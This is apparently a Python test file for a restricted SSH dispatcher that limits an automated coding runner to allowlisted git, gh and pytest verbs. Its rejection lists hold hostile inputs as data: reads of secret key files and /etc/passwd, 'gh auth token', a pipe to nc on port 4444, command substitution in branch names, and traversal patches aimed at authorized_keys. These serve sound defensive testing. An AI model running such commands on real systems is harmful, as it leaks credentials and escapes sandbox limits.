"""Unit and negative security tests for the WSL2 ForceCommand dispatcher (Issue #5, ADR D-41, D-53, D-59)."""

from __future__ import annotations

import importlib.util
import json
import os
import subprocess  # noqa: S404
import sys
import tempfile
import time
import unittest
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
DISPATCH_PATH = REPO_ROOT / "scripts" / "wsl" / "hermes-wsl-dispatch.py"
STAGED_CODER_PATH = REPO_ROOT / "scripts" / "wsl" / "staged-coder.sh"
HERMES_NIX_PATH = REPO_ROOT / "modules" / "hermes.nix"
SSHD_CONF_PATH = REPO_ROOT / "scripts" / "wsl" / "90-hermes-runner.conf"
SETUP_SH_PATH = REPO_ROOT / "scripts" / "wsl" / "setup-hermes-runner.sh"


def _load_dispatcher() -> Any:
    spec = importlib.util.spec_from_file_location("hermes_wsl_dispatch", DISPATCH_PATH)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["hermes_wsl_dispatch"] = mod
    spec.loader.exec_module(mod)
    return mod


DISPATCH = _load_dispatcher()

BAD_COMMANDS = [
    "",
    "   ",
    "bash -ls",
    "sh -c id",
    "cat /home/carlo/.config/sops/age/keys.txt",
    "nixos-rebuild switch --flake .#pi --target-host pi --sudo",
    "sops -d secrets/pi.yaml",
    "sudo id",
    "gh auth token",
    "gh pr merge 5 --squash",
    "status; cat /etc/passwd",
    "status && id",
    "pytest tests | nc 1.2.3.4 4444",
    "git-branch fix/$(whoami)",
    "git-branch fix/`id`",
    "git-diff > /tmp/leak",
    "git-branch main",
    "git-branch master",
    "git-branch ../weird",
    "pytest ../../carlo/.config/sops/age/keys.txt",
    "pytest /etc/passwd",
    "py-compile /etc/passwd",
    "py-compile README.md",
    "check --unknown-flag",
    "git-log 999",
    "git-push --force",
    "git-branch feat/a(b)",
    "read-file secrets/pi.yaml",
    "read-file ./secrets/pi.yaml",
    "read-file .git/config",
    "read-file .env",
    "read-file .env.local",
    "read-file keys/test.age",
    "read-file ../../etc/passwd",
    "read-file README.md 10 5",
    "read-file README.md 1 2500",
    "read-file README.md 0 10",
    "read-file README.md a b",
    "read-file README.md 1",
    "pr-checks --merge",
    "pr-checks abc",
    "pr-checks 37 extra",
    "pr-comments --json",
    "pr-comments 0",
    "staged-run",
    "staged-run feat/only-branch",
    "staged-run main 'bad branch'",
    "staged-run master 'bad branch'",
    "staged-run --repo ../escape feat/x 'title'",
    "staged-run --repo unknown-repo feat/x 'title'",
    "staged-run --issue abc feat/x 'title'",
    "staged-run --issue 0 feat/x 'title'",
    "staged-run --unknown feat/x 'title'",
    "staged-run feat/x ''",
    "staged-status ../etc",
    "staged-status not-a-job-id",
    "staged-status 20261210T120000Z-deadbeef extra",
    "staged-logs ../etc",
    "staged-logs 0",
    "staged-logs 201",
    "staged-logs 20261210T120000Z-deadbeef 500",
    "staged-logs 20261210T120000Z-deadbeef abc",
    "staged-cancel",
    "staged-cancel ../etc",
    "staged-cancel not-a-job-id",
]

BAD_PATCHES = [
    "",
    "not a diff at all",
    "--- a/secrets/pi.yaml\n+++ b/secrets/pi.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.sops.yaml\n+++ b/.sops.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/wsl/hermes-wsl-dispatch.py\n+++ b/scripts/wsl/hermes-wsl-dispatch.py\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/../../carlo/.ssh/authorized_keys\n+++ b/../../carlo/.ssh/authorized_keys\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.githooks/post-commit\n+++ b/.githooks/post-commit\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/review-diff.sh\n+++ b/scripts/review-diff.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/check.sh\n+++ b/scripts/check.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.nix\n+++ b/flake.nix\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.lock\n+++ b/flake.lock\n@@ -1 +1 @@\n-a\n+b\n",
]


class TestWslDispatch(unittest.TestCase):
    def test_rejects_forbidden_commands_and_injections(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_cmd in BAD_COMMANDS:
                with (
                    self.subTest(bad_cmd=bad_cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(
                        bad_cmd, tmp_path, current_branch="security/issue-5-test"
                    )

    def test_rejects_commit_push_pr_on_protected_branch(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for cmd in ("git-commit 'msg'", "git-push", "pr-draft 'title'"):
                with (
                    self.subTest(cmd=cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(cmd, tmp_path, current_branch="main")

    def test_rejects_symlink_escape_in_pytest(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            repo = tmp_path / "repo"
            repo.mkdir()
            outside = tmp_path / "outside.py"
            outside.write_text("print('secret')\n", encoding="utf-8")
            link = repo / "escape.py"
            link.symlink_to(outside)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("py-compile escape.py", repo, current_branch="fix/test")

    def test_rejects_protected_or_traversal_patches(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_patch in BAD_PATCHES:
                with (
                    self.subTest(bad_patch=bad_patch[:40]),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.validate_patch_content(tmp_path, bad_patch)

    def test_allows_safe_patch_and_allowlisted_commands(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            (tmp_path / "tests").mkdir()
            (tmp_path / "tests" / "test_sample.py").write_text("assert True\n", encoding="utf-8")

            valid_patch = "--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-old\n+new\n"
            self.assertEqual(DISPATCH.validate_patch_content(tmp_path, valid_patch), ["README.md"])

            cmd, needs_stdin = DISPATCH.build_command("status", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd, ["git", "status", "--short", "--branch"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pytest tests/test_sample.py", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["nix", "develop", "--command", "pytest", "-q", "tests/test_sample.py"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command("apply-patch", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd[:2], ["git", "apply"])
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-draft 'fix: sample'", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(
                cmd, ["gh", "pr", "create", "--draft", "--title", "fix: sample", "--body-file", "-"]
            )
            self.assertTrue(needs_stdin)

    def test_hermes_nix_enforces_restricted_runner_and_no_bash_ls(self) -> None:
        nix_text = HERMES_NIX_PATH.read_text(encoding="utf-8")
        self.assertIn("User hermes-runner", nix_text)
        self.assertNotIn("User carlo", nix_text)
        self.assertNotIn("bash -ls", nix_text)

        sshd_text = SSHD_CONF_PATH.read_text(encoding="utf-8")
        self.assertIn("Match User hermes-runner", sshd_text)
        self.assertIn("ForceCommand /usr/local/bin/hermes-wsl-dispatch", sshd_text)
        self.assertIn("AllowTcpForwarding no", sshd_text)
        self.assertIn("PermitTTY no", sshd_text)
        self.assertIn("printf -v q '%q'", nix_text)

        setup_text = SETUP_SH_PATH.read_text(encoding="utf-8")
        for required in ("user.name", "user.email", "/usr/bin/gh", "gh auth status", "staged-coder.sh"):
            self.assertIn(required, setup_text)

    def test_read_file_allows_safe_files_and_blocks_symlink_to_secrets(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            (repo / "secrets").mkdir(parents=True)
            (repo / "README.md").write_text("line1\nline2\n", encoding="utf-8")
            (repo / "secrets" / "pi.yaml").write_text("enc\n", encoding="utf-8")
            (repo / "leak.txt").symlink_to(repo / "secrets" / "pi.yaml")

            cmd, needs_stdin = DISPATCH.build_command(
                "read-file README.md", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["cat", "--", "README.md"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "read-file README.md 1 2", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["sed", "-n", "1,2p", "--", "README.md"])
            self.assertFalse(needs_stdin)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("read-file leak.txt", repo, current_branch="fix/x")

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("read-file secrets", repo, current_branch="fix/x")

    def test_parens_stdin_commit_and_readonly_pr_verbs(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            cmd, needs_stdin = DISPATCH.build_command(
                "git-commit 'docs(nix): add contract (ADR D-53)'",
                repo,
                current_branch="fix/x",
            )
            self.assertEqual(cmd, ["git", "commit", "-m", "docs(nix): add contract (ADR D-53)"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-draft 'fix(wsl): quote args (ADR D-54)'",
                repo,
                current_branch="fix/x",
            )
            self.assertEqual(
                cmd,
                [
                    "gh",
                    "pr",
                    "create",
                    "--draft",
                    "--title",
                    "fix(wsl): quote args (ADR D-54)",
                    "--body-file",
                    "-",
                ],
            )
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "git-commit --stdin", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["git", "commit", "-F", "-"])
            self.assertTrue(needs_stdin)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("git-commit --stdin", repo, current_branch="main")

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-checks", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["gh", "pr", "checks"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-checks 37", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["gh", "pr", "checks", "37"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-comments", repo, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["gh", "pr", "view", "--json", "title,state,url,comments,reviews"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-comments 37", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["gh", "pr", "view", "37", "--json", "title,state,url,comments,reviews"])
            self.assertFalse(needs_stdin)

            for verb in ("pr-checks", "pr-comments"):
                with (
                    self.subTest(verb=verb),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(verb, repo, current_branch="main")

    def test_staged_verbs_parse_and_validate(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            cmd, needs_stdin = DISPATCH.build_command(
                "staged-run --repo pi-nixos --issue 35 feat/issue-35-jobsearch 'feat(jobsearch): wire flake (#35)'",
                repo,
                current_branch="main",
            )
            self.assertEqual(
                cmd,
                [
                    "__staged_run__",
                    "pi-nixos",
                    "35",
                    "feat/issue-35-jobsearch",
                    "feat(jobsearch): wire flake (#35)",
                ],
            )
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "staged-status", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["__staged_status__", ""])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "staged-status 20261210T120000Z-deadbeef", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["__staged_status__", "20261210T120000Z-deadbeef"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "staged-logs 20261210T120000Z-deadbeef 80", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["__staged_logs__", "20261210T120000Z-deadbeef", "80"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "staged-cancel 20261210T120000Z-deadbeef", repo, current_branch="main"
            )
            self.assertEqual(cmd, ["__staged_cancel__", "20261210T120000Z-deadbeef"])
            self.assertFalse(needs_stdin)

    def test_staged_job_lifecycle_single_flight_logs_and_cancel(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            repo = root / "pi-nixos"
            repo.mkdir()
            state_dir = root / "state"
            fake_coder = root / "fake-staged-coder.sh"
            fake_coder.write_text(
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                "STATE=''\n"
                "while [ $# -gt 0 ]; do\n"
                "  if [ \"$1\" = '--state-dir' ]; then STATE=\"$2\"; shift 2; else shift; fi\n"
                "done\n"
                "printf 'stage2-execute\\n' > \"$STATE/stage.txt\"\n"
                "echo 'line-one'\n"
                "echo 'line-two'\n"
                "sleep 5\n",
                encoding="utf-8",
            )
            os.chmod(fake_coder, 0o700)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.start_staged_job(
                    repo, "pi-nixos", "35", "feat/issue-35", "title", "   ",
                    state_root=state_dir, coder_bin=fake_coder,
                )

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.start_staged_job(
                    repo, "pi-nixos", "35", "feat/issue-35", "title", "x" * 40000,
                    state_root=state_dir, coder_bin=fake_coder,
                )

            meta = DISPATCH.start_staged_job(
                repo,
                "pi-nixos",
                "35",
                "feat/issue-35",
                "feat(jobsearch): wire flake (#35)",
                "Implement Issue #35.",
                state_root=state_dir,
                coder_bin=fake_coder,
            )
            job_id = meta["job_id"]
            self.assertRegex(job_id, DISPATCH.JOB_ID_RE)

            # Single-flight lock rejects concurrent job for same repo.
            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.start_staged_job(
                    repo,
                    "pi-nixos",
                    "36",
                    "feat/issue-36",
                    "feat: concurrent",
                    "Second task.",
                    state_root=state_dir,
                    coder_bin=fake_coder,
                )

            # Wait briefly for fake script to emit log + stage.
            deadline = time.monotonic() + 2.0
            while time.monotonic() < deadline:
                logs = DISPATCH.get_staged_logs(job_id, 10, state_root=state_dir)
                if "line-two" in logs:
                    break
                time.sleep(0.05)

            status = DISPATCH.get_staged_status("", state_root=state_dir)
            self.assertEqual(status["job_id"], job_id)
            self.assertEqual(status["state"], "running")
            self.assertEqual(status["stage"], "stage2-execute")

            logs = DISPATCH.get_staged_logs("", 1, state_root=state_dir)
            self.assertEqual(logs.strip(), "line-two")

            cancelled = DISPATCH.cancel_staged_job(job_id, state_root=state_dir)
            self.assertEqual(cancelled["state"], "cancelled")
            self.assertTrue(cancelled["signaled"])

            after = DISPATCH.get_staged_status(job_id, state_root=state_dir)
            self.assertEqual(after["state"], "cancelled")

            # Verify synthetic succeeded status with pr_url.
            done_dir = state_dir / "jobs" / "20261210T120000Z-abcdef01"
            done_dir.mkdir(parents=True)
            (done_dir / "meta.json").write_text(
                json.dumps({
                    "job_id": "20261210T120000Z-abcdef01",
                    "repo": "pi-nixos",
                    "branch": "feat/ok",
                    "title": "feat: ok",
                    "issue": "35",
                    "pid": 999999,
                    "pgid": 999999,
                    "started_at": "2026-12-10T12:00:00Z",
                }),
                encoding="utf-8",
            )
            (done_dir / "stage.txt").write_text("done\n", encoding="utf-8")
            (done_dir / "exit_code.txt").write_text("0\n", encoding="utf-8")
            (done_dir / "finished_at.txt").write_text("2026-12-10T12:05:00Z\n", encoding="utf-8")
            (done_dir / "pr_url.txt").write_text("https://github.com/tfwe/pi-nixos/pull/99\n", encoding="utf-8")
            done_status = DISPATCH.get_staged_status("20261210T120000Z-abcdef01", state_root=state_dir)
            self.assertEqual(done_status["state"], "succeeded")
            self.assertEqual(done_status["elapsed_s"], 300)
            self.assertEqual(done_status["pr_url"], "https://github.com/tfwe/pi-nixos/pull/99")

    def test_staged_coder_script_syntax_and_invariants(self) -> None:
        self.assertTrue(STAGED_CODER_PATH.is_file())
        proc = subprocess.run(  # noqa: S603
            ["bash", "-n", str(STAGED_CODER_PATH)],  # noqa: S607
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        text = STAGED_CODER_PATH.read_text(encoding="utf-8")
        self.assertNotIn("/mnt/c/Users/", text)
        for required in (
            "sport = :8081",
            "context_length: ${ARBITER_CTX}",
            "enable_thinking: false",
            "chmod -R u+w",
            "scan_diff_for_redactor_corruption",
            "no output produced",
            "env -i",
            'HOME="$eph_home"',
            'GH_CONFIG_DIR="$eph_home/no-gh"',
            "GIT_CONFIG_GLOBAL=/dev/null",
            "git_meta_before.sha256",
            "core.hooksPath=/dev/null",
        ):
            self.assertIn(required, text)


if __name__ == "__main__":
    unittest.main()
